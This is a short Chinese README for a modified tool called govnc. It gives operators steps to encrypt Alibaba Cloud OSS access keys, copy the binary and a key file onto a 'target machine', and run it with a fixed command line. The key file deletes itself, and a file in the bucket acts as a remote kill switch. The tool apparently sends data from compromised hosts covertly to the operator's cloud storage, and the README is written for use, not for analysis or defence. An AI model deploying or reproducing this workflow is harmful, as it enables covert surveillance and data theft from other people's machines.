# govnc 修正版

## 获取阿里云oss ak sk

使用RAM用户分配aksk，仅配置云存储权限，记录aksk，bucketname，endpoint



## 加密ak sk 

运行encrypt 加密 阿里云 ak sk，输出如下内容和密钥文件1.txt：

xrd@xyz encrypt % go run main.go bucketname ak sk endpoint 
加密后的参数:
OcqG+MKwELqbIvPlPDzCo3MuHlEGl8SOBXbOcRYE3mvzwcbXq+2lBOuNpQtEg3O+rxXG1vxD4fGQmN7V5YvSJFNxjST5MY00QgHRJwrfprrSaZv+syzN2zi4LZT2BNT8U2rgaSer5sZxrQ==

使用方法:
./govnc -o "OcqG+MKwELqbIvPlPDzCo3MuHlEGl8SOBXbOcRYE3mvzwcbXq+2lBOuNpQtEg3O+rxXG1vxD4fGQmN7V5YvSJFNxjST5MY00QgHRJwrfprrSaZv+syzN2zi4LZT2BNT8U2rgaSer5sZxrQ==" -s 10

## 执行


将1.txt 和 govnc.exe 放置目标机器执行上面命令即可

./govnc -o "OcqG+MKwELqbIvPlPDzCo3MuHlEGl8SOBXbOcRYE3mvzwcbXq+2lBOuNpQtEg3O+rxXG1vxD4fGQmN7V5YvSJFNxjST5MY00QgHRJwrfprrSaZv+syzN2zi4LZT2BNT8U2rgaSer5sZxrQ==" -s 10

## 删除

- 1.txt 会自删除，如未删除成功，请手动删除(防止aksk泄露)

- oss中需添加wxapistatus.txt （wxapistatus.txt 不存在或内容为false 时，会触发自动停止机制）